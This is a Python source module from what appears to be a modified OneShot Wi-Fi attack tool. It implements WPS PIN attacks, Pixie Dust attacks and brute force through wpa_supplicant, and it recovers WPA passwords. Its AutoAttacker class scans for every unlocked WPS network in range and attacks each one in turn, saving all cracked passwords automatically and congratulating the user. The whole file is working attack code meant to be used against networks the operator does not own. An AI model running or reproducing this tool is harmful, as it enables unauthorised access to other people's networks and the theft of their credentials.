# -*- coding: utf-8 -*-
"""
This module contains the attack logic.
"""

import sys
import os
import time
import subprocess
import shutil
import tempfile
import socket
import pathlib
import codecs
import csv
import random
import json
import signal
from datetime import datetime

from .models import PixiewpsData, ConnectionStatus, BruteforceStatus
from .wps import WPSpin
from .utils import get_hex, die
from .scanner import WiFiScanner


class Companion:
    """Main application part"""
    def __init__(self, interface, save_result=False, print_debug=False):
        self.interface = interface
        self.save_result = save_result
        self.print_debug = print_debug

        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write(f'ctrl_interface={self.tempdir}\nctrl_interface_group=root\nupdate_config=1\n')
            self.tempconf = temp.name
        self.wpas_ctrl_path = f"{self.tempdir}/{interface}"
        self._init_wpa_supplicant()

        self.res_socket_file = f"{tempfile._get_default_tempdir()}/{next(tempfile._get_candidate_names())}"
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.retsock.bind(self.res_socket_file)

        self.pixie_creds = PixiewpsData()
        self.connection_status = ConnectionStatus()

        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.OneShot/sessions/'
        self.pixiewps_dir = f'{user_home}/.OneShot/pixiewps/'
        self.reports_dir = os.path.dirname(os.path.realpath(__file__)) + '/../reports/'
        if not os.path.exists(self.sessions_dir):
            os.makedirs(self.sessions_dir)
        if not os.path.exists(self.pixiewps_dir):
            os.makedirs(self.pixiewps_dir)
        if not os.path.exists(self.reports_dir):
             # fallback to current directory reports
            self.reports_dir = os.path.join(os.getcwd(), 'reports/')
            os.makedirs(self.reports_dir, exist_ok=True)

        self.generator = WPSpin()
        self.bruteforce = None

    def _init_wpa_supplicant(self):
        print('[*] Running wpa_supplicant…')
        cmd = f'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{self.interface} -c{self.tempconf}'
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                     stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        # Waiting for wpa_supplicant control interface initialization
        while True:
            ret = self.wpas.poll()
            if ret is not None and ret != 0:
                raise ValueError(f'wpa_supplicant returned an error: {self.wpas.communicate()[0]}')
            if os.path.exists(self.wpas_ctrl_path):
                break
            time.sleep(.1)

    def send_only(self, command):
        """Sends command to wpa_supplicant"""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)

    def send_and_receive(self, command):
        """Sends command to wpa_supplicant and returns the reply"""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        (b, _) = self.retsock.recvfrom(4096)
        inmsg = b.decode('utf-8', errors='replace')
        return inmsg

    @staticmethod
    def _explain_wpas_not_ok_status(command: str, respond: str):
        if command.startswith(('WPS_REG', 'WPS_PBC')):
            if respond == 'UNKNOWN COMMAND':
                return ('[!] It looks like your wpa_supplicant is compiled without WPS protocol support. '
                        'Please build wpa_supplicant with WPS support ("CONFIG_WPS=y")')
        return '[!] Something went wrong — check out debug log'

    def _handle_wpas(self, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        line = line.rstrip('\n')

        if verbose:
            sys.stderr.write(line + '\n')

        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                n = int(line.split('Building Message M')[1].replace('D', ''))
                self.connection_status.last_m_message = n
                print('[*] Sending WPS Message M{}…'.format(n))
            elif 'Received M' in line:
                n = int(line.split('Received M')[1])
                self.connection_status.last_m_message = n
                print('[*] Received WPS Message M{}'.format(n))
                if n == 5:
                    print('[+] The first half of the PIN is valid')
            elif 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                print('[*] Received WSC NACK')
                print('[-] Error: wrong PIN code')
            elif 'Enrollee Nonce' in line and 'hexdump' in line:
                self.pixie_creds.e_nonce = get_hex(line)
                if pixiemode:
                    print('[P] E-Nonce: {}'.format(self.pixie_creds.e_nonce))
            elif 'DH own Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pkr = get_hex(line)
                if pixiemode:
                    print('[P] PKR: {}'.format(self.pixie_creds.pkr))
            elif 'DH peer Public Key' in line and 'hexdump' in line:
                self.pixie_creds.pke = get_hex(line)
                if pixiemode:
                    print('[P] PKE: {}'.format(self.pixie_creds.pke))
            elif 'AuthKey' in line and 'hexdump' in line:
                self.pixie_creds.authkey = get_hex(line)
                if pixiemode:
                    print('[P] AuthKey: {}'.format(self.pixie_creds.authkey))
            elif 'E-Hash1' in line and 'hexdump' in line:
                self.pixie_creds.e_hash1 = get_hex(line)
                if pixiemode:
                    print('[P] E-Hash1: {}'.format(self.pixie_creds.e_hash1))
            elif 'E-Hash2' in line and 'hexdump' in line:
                self.pixie_creds.e_hash2 = get_hex(line)
                if pixiemode:
                    print('[P] E-Hash2: {}'.format(self.pixie_creds.e_hash2))
            elif 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
        elif ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                print('[*] Scanning…')
        elif ('WPS-FAIL' in line) and (self.connection_status.status != ''):
            self.connection_status.status = 'WPS_FAIL'
            print('[-] wpa_supplicant returned WPS-FAIL')
        elif 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            if 'SSID' in line:
                self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            print('[*] Authenticating…')
        elif 'Authentication response' in line:
            print('[+] Authenticated')
        elif 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            if 'SSID' in line:
                self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            print('[*] Associating with AP…')
        elif ('Associated with' in line) and (self.interface in line):
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print('[+] Associated with {} (ESSID: {})'.format(bssid, self.connection_status.essid))
            else:
                print('[+] Associated with {}'.format(bssid))
        elif 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            print('[*] Sending EAPOL Start…')
        elif 'EAP entering state IDENTITY' in line:
            print('[*] Received Identity Request')
        elif 'using real identity' in line:
            print('[*] Sending Identity Response…')
        elif pbc_mode and ('selected BSS ' in line):
            bssid = line.split('selected BSS ')[-1].split()[0].upper()
            self.connection_status.bssid = bssid
            print('[*] Selected AP: {}'.format(bssid))

        return True

    def _run_pixiewps(self, showcmd=False, full_range=False):
        print("[*] Running Pixiewps…")
        cmd = self.pixie_creds.get_pixie_cmd(full_range)
        if showcmd:
            print(cmd)
        r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=sys.stdout, encoding='utf-8', errors='replace', check=False)
        print(r.stdout)
        if r.returncode == 0:
            lines = r.stdout.splitlines()
            for line in lines:
                if ('[+]' in line) and ('WPS pin' in line):
                    pin = line.split(':')[-1].strip()
                    if pin == '<empty>':
                        pin = "''"
                    return pin
        return False

    def _credential_print(self, wps_pin=None, wpa_psk=None, essid=None):
        print(f"[+] WPS PIN: '{wps_pin}'")
        print(f"[+] WPA PSK: '{wpa_psk}'")
        print(f"[+] AP SSID: '{essid}'")

    def _save_result(self, bssid, essid, wps_pin, wpa_psk):
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)
        # Save to the requested file name
        filename = self.reports_dir + 'All WIFI Password And WPS Pin'
        date_str = datetime.now().strftime("%d.%m.%Y %H:%M")
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write('{}\nBSSID: {}\nESSID: {}\nWPS PIN: {}\nWPA PSK: {}\n\n'.format(
                        date_str, bssid, essid, wps_pin, wpa_psk
                    )
            )
        write_table_header = not os.path.isfile(self.reports_dir + 'stored.csv')
        with open(self.reports_dir + 'stored.csv', 'a', newline='', encoding='utf-8') as file:
            csv_writer = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if write_table_header:
                csv_writer.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csv_writer.writerow([date_str, bssid, essid, wps_pin, wpa_psk])
        print(f'[i] Credentials saved to {filename}.txt, stored.csv')

    def _save_pin(self, bssid, pin):
        filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
        with open(filename, 'w', encoding='utf-8') as file:
            file.write(pin)
        print('[i] PIN saved in {}'.format(filename))

    def _prompt_wpspin(self, bssid):
        pins = self.generator.get_suggested(bssid)
        if len(pins) > 1:
            print(f'PINs generated for {bssid}:')
            print('{:<3} {:<10} {:<}'.format('#', 'PIN', 'Name'))
            for i, pin in enumerate(pins):
                number = '{})'.format(i + 1)
                line = '{:<3} {:<10} {:<}'.format(
                    number, pin['pin'], pin['name'])
                print(line)
            while True:
                pin_no = input('Select the PIN: ')
                try:
                    if int(pin_no) in range(1, len(pins)+1):
                        pin = pins[int(pin_no) - 1]['pin']
                        break
                    else:
                        raise IndexError
                except (ValueError, IndexError):
                    print('Invalid number')
        elif len(pins) == 1:
            pin = pins[0]
            print('[i] The only probable PIN is selected:', pin['name'])
            pin = pin['pin']
        else:
            return None
        return pin

    def _wps_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        self.pixie_creds.clear()
        self.connection_status.clear()
        self.wpas.stdout.read(300)   # Clean the pipe
        if pbc_mode:
            if bssid:
                print(f"[*] Starting WPS push button connection to {bssid}…")
                cmd = f'WPS_PBC {bssid}'
            else:
                print("[*] Starting WPS push button connection…")
                cmd = 'WPS_PBC'
        else:
            print(f"[*] Trying PIN '{pin}'…")
            cmd = f'WPS_REG {bssid} {pin}'
        r = self.send_and_receive(cmd)
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            print(self._explain_wpas_not_ok_status(cmd, r))
            return False

        while True:
            res = self._handle_wpas(pixiemode=pixiemode, pbc_mode=pbc_mode, verbose=verbose)
            if not res:
                break
            if self.connection_status.status == 'WSC_NACK':
                break
            elif self.connection_status.status == 'GOT_PSK':
                break
            elif self.connection_status.status == 'WPS_FAIL':
                break

        self.send_only('WPS_CANCEL')
        return False

    def single_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False, showpixiecmd=False,
                          pixieforce=False, store_pin_on_fail=False):
        if not pin:
            if pixiemode:
                try:
                    # Try using the previously calculated PIN
                    filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                    with open(filename, 'r', encoding='utf-8') as file:
                        t_pin = file.readline().strip()
                        if input('[?] Use previously calculated PIN {}? [n/Y] '.format(t_pin)).lower() != 'n':
                            pin = t_pin
                        else:
                            raise FileNotFoundError
                except FileNotFoundError:
                    pin = self.generator.get_likely(bssid) or '12345670'
            elif not pbc_mode:
                # If not pixiemode, ask user to select a pin from the list
                pin = self._prompt_wpspin(bssid) or '12345670'
        if pbc_mode:
            self._wps_connection(bssid, pbc_mode=pbc_mode)
            bssid = self.connection_status.bssid
            pin = '<PBC mode>'
        elif store_pin_on_fail:
            try:
                self._wps_connection(bssid, pin, pixiemode)
            except KeyboardInterrupt:
                print("\nAborting…")
                self._save_pin(bssid, pin)
                return False
        else:
            self._wps_connection(bssid, pin, pixiemode)

        if self.connection_status.status == 'GOT_PSK':
            self._credential_print(pin, self.connection_status.wpa_psk, self.connection_status.essid)
            # Always save credentials to file, regardless of self.save_result
            self._save_result(bssid, self.connection_status.essid, pin, self.connection_status.wpa_psk)
            if not pbc_mode:
                # Try to remove temporary PIN file
                filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                try:
                    os.remove(filename)
                except FileNotFoundError:
                    pass
            return True
        elif pixiemode:
            if self.pixie_creds.got_all():
                pin = self._run_pixiewps(showpixiecmd, pixieforce)
                if pin:
                    return self.single_connection(bssid, pin, pixiemode=False, store_pin_on_fail=True)
                return False
            else:
                print('[!] Not enough data to run Pixie Dust attack')
                return False
        else:
            if store_pin_on_fail:
                # Saving Pixiewps calculated PIN if can't connect
                self._save_pin(bssid, pin)
            return False

    def smart_bruteforce(self, bssid, start_pin=None, delay=None):
        # Random 8-digit WPS PINs with valid checksum
        tried_pins = set()
        self.bruteforce = BruteforceStatus()
        while True:
            # Generate random 7-digit base
            base_pin = random.randint(0, 9999999)
            base_pin_str = str(base_pin).zfill(7)
            pin_int = int(base_pin_str)
            checksum = self.generator.checksum(pin_int)
            pin = base_pin_str + str(checksum)
            if pin in tried_pins:
                continue
            tried_pins.add(pin)
            self.bruteforce.register_attempt(pin)
            self.single_connection(bssid, pin)
            if self.connection_status.status == 'GOT_PSK':
                break
            if delay:
                time.sleep(delay)
            # Optional: stop after a very large number of attempts to avoid infinite loop
            if len(tried_pins) >= 10000000:  # All possible 7-digit bases
                print('Tried all possible random pins!')
                break

    def cleanup(self):
        self.retsock.close()
        self.wpas.terminate()
        if os.path.exists(self.res_socket_file):
            os.remove(self.res_socket_file)
        shutil.rmtree(self.tempdir, ignore_errors=True)
        if os.path.exists(self.tempconf):
            os.remove(self.tempconf)

    def __del__(self):
        self.cleanup()


class AutoAttacker:
    """Auto attack system for high vulnerability networks"""
    def __init__(self, interface="wlan0", timeout=30):
        self.interface = interface
        self.timeout = timeout
        self.companion = None
        self.scanner = None
        self.vulnerable_targets = []
        self.attacked_targets = set()

    def auto_find_and_attack(self):
        """Automatically find and attack ALL networks with timeout"""
        print("[*] 🚀 Starting Enhanced Auto Attack Mode...")
        print(f"[*] 🎯 Will try EVERY WPS network with Pixie Dust ({self.timeout} seconds each)")
        print("[*] 📡 Scanning for ALL WPS networks...")

        # Initialize scanner - scan ALL networks, not just vulnerable ones
        try:
            with open('vulnwsc.txt', 'r', encoding='utf-8') as file:
                vuln_list = file.read().splitlines()
        except FileNotFoundError:
            vuln_list = []

        self.scanner = WiFiScanner(self.interface, vuln_list, reverse_scan=False)
        networks = self.scanner.iw_scanner()

        if not networks:
            print("[-] No WPS networks found")
            return

        # Get ALL WPS networks (not just vulnerable ones)
        all_networks = []
        for _, network in networks.items():
            if network.get('WPS') and not network.get('WPS locked', False):
                all_networks.append(network)

        if not all_networks:
            print("[-] No attackable WPS networks found")
            return

        # Sort by signal strength (strongest first)
        all_networks.sort(key=lambda x: x.get('Level', -100), reverse=True)

        total_networks = len(all_networks)
        print(f"[+] Found {total_networks} WPS networks to attack!")
        print(f"[*] ⏱️  Each attack will timeout after {self.timeout} seconds")
        print(f"[*] 📊 Estimated total time: {total_networks * self.timeout / 60:.1f} minutes")
        print("")

        successful_attacks = 0
        failed_attacks = 0
        start_time_all = time.time()

        # Auto attack EVERY network
        for i, network in enumerate(all_networks, 1):
            bssid = network['BSSID']
            essid = network['ESSID']
            signal_str = network.get('Level', 'Unknown')

            if bssid in self.attacked_targets:
                print(f"[{i}/{total_networks}] ⏭️  Skipping {essid} (already attacked)")
                continue

            print(f"\n[{i}/{total_networks}] 🎯 Attacking: {essid}")
            print(f"[*] 📶 BSSID: {bssid} | Signal: {signal_str} dBm")
            print(f"[*] ⏱️  Timeout: {self.timeout} seconds | Remaining: {total_networks - i} networks")

            self.attacked_targets.add(bssid)

            # Initialize companion for attack
            self.companion = Companion(self.interface, save_result=True)

            # Try Pixie Dust with timeout
            start_time = time.time()
            success = self._pixie_attack_with_timeout(self.companion, bssid, timeout=self.timeout)
            elapsed_time = time.time() - start_time

            if success:
                successful_attacks += 1
                print(f"[+] ✅ SUCCESS! Cracked {essid} in {elapsed_time:.1f} seconds")
                print(f"[+] 🎉 Total successful: {successful_attacks}/{i}")
                self._save_to_auto_results(bssid, essid, f"Auto Pixie Dust ({elapsed_time:.1f}s)")
            else:
                failed_attacks += 1
                print(f"[-] ❌ Failed to crack {essid} after {elapsed_time:.1f} seconds")
                print(f"[*] 📊 Failed: {failed_attacks} | Success: {successful_attacks}")

            self.companion.cleanup()

            # Progress summary
            progress = (i / total_networks) * 100
            print(f"[*] 📈 Progress: {progress:.1f}% ({i}/{total_networks})")

            # Small delay between attacks
            if i < total_networks:
                print("[*] ⏳ Waiting 3 seconds before next attack...")
                time.sleep(3)

        # Final summary
        print("\n" + "="*60)
        print("🎯 AUTO ATTACK SUMMARY")
        print("="*60)
        print(f"📊 Total Networks Scanned: {total_networks}")
        print(f"✅ Successful Attacks: {successful_attacks}")
        print(f"❌ Failed Attacks: {failed_attacks}")
        print(f"📈 Success Rate: {(successful_attacks/total_networks)*100:.1f}%")
        print(f"⏱️  Total Time: {(time.time() - start_time_all)/60:.1f} minutes")
        print("="*60)

        if successful_attacks > 0:
            print(f"🎉 Congratulations! You cracked {successful_attacks} networks!")
            print("💾 All passwords saved to files automatically")
        else:
            print("😔 No networks were cracked this time")
            print("💡 Try again later or use manual targeting")

    def _pixie_attack_with_timeout(self, companion, bssid, timeout=30):
        """Pixie Dust attack with timeout"""

        class TimeoutException(Exception):
            pass

        def timeout_handler(signum, frame):
            raise TimeoutException("Attack timed out")

        try:
            # Set alarm for timeout
            signal.signal(signal.SIGALRM, timeout_handler)
            signal.alarm(timeout)

            print(f"[*] 🧚 Starting Pixie Dust attack (max {timeout}s)...")
            success = companion.single_connection(bssid, pixiemode=True)

            # Cancel alarm
            signal.alarm(0)
            return success

        except TimeoutException:
            print(f"[*] ⏰ Attack timed out after {timeout} seconds")
            signal.alarm(0)
            return False
        except Exception as e:
            print(f"[-] ❌ Attack error: {e}")
            signal.alarm(0)
            return False

    def _save_to_auto_results(self, bssid, essid, method):
        """Save auto attack results"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        result_line = f"{timestamp} | {bssid} | {essid} | {method} | SUCCESS\n"

        with open("auto_attack_results.txt", "a", encoding="utf-8") as f:
            f.write(result_line)
